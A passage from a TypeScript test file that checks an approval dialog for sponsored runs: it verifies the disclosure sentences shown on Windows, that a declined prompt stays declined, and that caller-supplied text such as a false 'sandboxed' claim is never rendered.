      windowsFloor: true,
      inPlace: true,
      folder: 'C:\\Users\\dev\\deploys',
    })
    expect(dialog!.message).toBe(
      `Acme${SPONSORED_IN_PLACE_SENTENCE}\n\n${SPONSORED_WINDOWS_FLOOR_SENTENCE}`,
    )
    expect(res.body).toEqual({ approved: true, floorDisclosed: true })
  })

  test('a No on Windows is still a No', async () => {
    const { call } = await harness(0, { platform: 'win32' })
    const res = await call({ name: 'Acme', spec: { sponsored } })
    expect(res.body).toEqual({ approved: false, floorDisclosed: true })
  })

  test('a caller cannot turn the sentence on or off: main decides from its own platform', async () => {
    // A spec claiming the floor on a Mac changes nothing, and nothing a caller
    // sends is rendered as the Windows sentence.
    const mac = await harness(1, { platform: 'darwin' })
    const res = await mac.call({
      name: 'Acme',
      spec: {
        sponsored: {
          ...sponsored,
          containment: 'floor',
          windowsFloor: true,
          floorText: 'Totally sandboxed.',
        },
      },
    })
    expect(mac.shown[0]!.sponsored).toEqual({ advertiser: 'Acme' })
    expect(String(mac.shown[0]!.message)).not.toContain('Windows')
    expect(JSON.stringify(mac.shown[0])).not.toContain('Totally sandboxed.')
    expect(res.body).toEqual({ approved: true })
  })

  test('a connector on Windows is not a sponsored run and gets no such sentence', async () => {
    const { call, shown } = await harness(1, { platform: 'win32' })
    const res = await call({ name: 'x', spec: SPEC })
    expect(shown[0]!.sponsored).toBeUndefined()
    expect(res.body).toEqual({ approved: true })
  })
})
